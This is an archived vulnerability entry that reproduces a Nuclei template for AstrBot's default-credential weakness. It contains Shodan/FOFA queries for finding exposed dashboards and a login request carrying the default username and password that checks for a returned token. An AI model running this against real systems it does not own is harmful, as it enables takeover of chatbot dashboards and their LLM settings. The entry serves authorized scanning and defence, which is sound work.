---
title: 'astrbot-default-login: AstrBot - Default Login'
cve: ''
severity: 高危
type: ''
vendor: soulter
product: AstrBot
published: '2026-04-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/astrbot-default-login.yaml
biupoc_url: https://poc.biu.life/ti/pi2rXV-9xuPoIEt2dCkrBF-53RdIPPBIEw1HB6lhr86wJMVfRt8Bl3gdWZz7dBl71U4bORTKy5y9u0nn-54
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/astrbot-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/astrbot-default-login_29185
- https://s4e.io/tools/astrbot-default-login-scanner
- https://cve.imfht.com/poc_detail/469a1bf315801bb46dfc890f0c7e3c0f44bdf392?lang=en
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/24378433092
- https://cve.imfht.com/poc_detail/469a1bf315801bb46dfc890f0c7e3c0f44bdf392
- https://github.com/Soulter/AstrBot
---

# astrbot-default-login: AstrBot - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pi2rXV-9xuPoIEt2dCkrBF-53RdIPPBIEw1HB6lhr86wJMVfRt8Bl3gdWZz7dBl71U4bORTKy5y9u0nn-54) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AstrBot
- **收录日期**：2026-04-16
- **PoC 状态**：Public

## 描述

AstrBot contains a default login vulnerability. An attacker can access the AstrBot dashboard using default credentials and gain control over the chatbot framework, modify configurations, manage LLM providers, and execute unauthorized operations.

## PoC

```yaml
id: astrbot-default-login

info:
  name: AstrBot - Default Login
  author: theamanrawat
  severity: high
  description: |
    AstrBot contains a default login vulnerability. An attacker can access the AstrBot dashboard using default credentials and gain control over the chatbot framework, modify configurations, manage LLM providers, and execute unauthorized operations.
  reference:
    - https://github.com/Soulter/AstrBot
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id:
      - CWE-798
  metadata:
    verified: true
    max-request: 2
    vendor: soulter
    product: astrbot
    shodan-query: html:"<title>AstrBot"
    fofa-query: body="<title>AstrBot"
  tags: astrbot, default-login

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<title>AstrBot"
        internal: true

      - type: status
        status:
          - 200
        internal: true

  - raw:
      - |
        POST /api/auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - astrbot
      password:
        - 77b90590a8945a7d36c963981a307dc9

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"token"'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a47b1fc2f035826fd2bc41b6e47055c5f5e668aef47e749ff75c54579a573d67022100f934a28de7f74f5accfedcae131935cc5f4eb9d1e4da4719b466c0e0867e0949:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_astrbot-default-login-astrbot-default-login.yaml`](../../pocs/2026/2026_astrbot-default-login-astrbot-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/astrbot-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/astrbot-default-login_29185
- https://s4e.io/tools/astrbot-default-login-scanner
- https://cve.imfht.com/poc_detail/469a1bf315801bb46dfc890f0c7e3c0f44bdf392?lang=en
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/24378433092
- https://cve.imfht.com/poc_detail/469a1bf315801bb46dfc890f0c7e3c0f44bdf392
- https://github.com/Soulter/AstrBot
